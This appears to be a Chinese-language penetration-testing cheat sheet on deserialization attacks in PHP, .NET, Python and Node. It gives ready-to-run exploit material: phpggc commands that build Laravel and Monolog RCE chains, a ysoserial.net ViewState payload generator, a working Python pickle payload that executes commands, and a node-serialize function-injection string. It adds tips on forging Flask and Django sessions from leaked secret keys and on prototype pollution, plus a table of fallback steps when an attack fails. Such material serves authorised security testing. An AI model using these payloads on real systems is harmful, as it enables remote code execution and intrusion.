# PHP / .NET / Python / Node

## PHP

识别：

```text
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:4:"user";}
a:2:{i:0;s:1:"a";i:1;s:1:"b";}
```

利用：

```bash
phpggc -l                       # 可用链
phpggc -b Laravel/RCE1 system id
phpggc -b Monolog/RCE1 exec 'id'
```

要点：

- `__wakeup` / `__destruct` / `__toString` 是链上的关键魔术方法
- `Phar` 反序列化：文件操作函数（`file_exists`、`getimagesize`）触发 phar 元数据
- `b:1` 与 `b:2` 在 `==` 下都真，type juggling 可绕口令
- 属性可见性影响序列化名字：`\0类名\0属性`（private）、`\0*\0属性`（protected）

## .NET

识别：

- `__VIEWSTATE` + `__VIEWSTATEGENERATOR`：找 `machineKey`（web.config 泄漏、默认值、已知 CVE）
- `BinaryFormatter` / `ObjectStateFormatter` / `LosFormatter`
- JSON 库：`TypeNameHandling=All` 的 Newtonsoft

工具：

```bash
ysoserial.net -g TypeConfuseDelegate -f ObjectStateFormatter -c "calc" -o base64
```

判定：ViewState 解不开先确认 machineKey；有 key 后生成合法 ViewState 才算命中。

## Python

```python
import pickle, base64, os, subprocess
class R:
    def __reduce__(self):
        return (subprocess.check_output, (["id"],))
print(base64.b64encode(pickle.dumps(R(), protocol=2)).decode())
```

- Flask session：若签名密钥泄漏，可直接伪造（`flask-unsign`）
- Django signed cookie：`SECRET_KEY` 泄漏后可伪造
- 入口：`.pkl` 上传、`application/x-python-pickle`、Redis 缓存对象

## Node

- `node-serialize`：`{"rce":"_$$ND_FUNC$$_function(){...}()"}`（IIFE 才会执行）
- `serialize-javascript` 旧版本 + `eval`
- 原型链污染：`__proto__` / `constructor.prototype` 进入 `merge`、`lodash.merge`

判定：先确认库与版本，再构造最小执行串；无回显用 OAST。

## 通用失败分支

| 现象 | 下一步 |
| --- | --- |
| 数据被加密/签名 | 找密钥或换入口 |
| 魔术方法被禁用 | 换链，找未禁用类 |
| 反序列化在异步队列 | 从队列消费者日志/回连确认 |
| 只影响单次请求 | 记录为低危，除非能横向 |
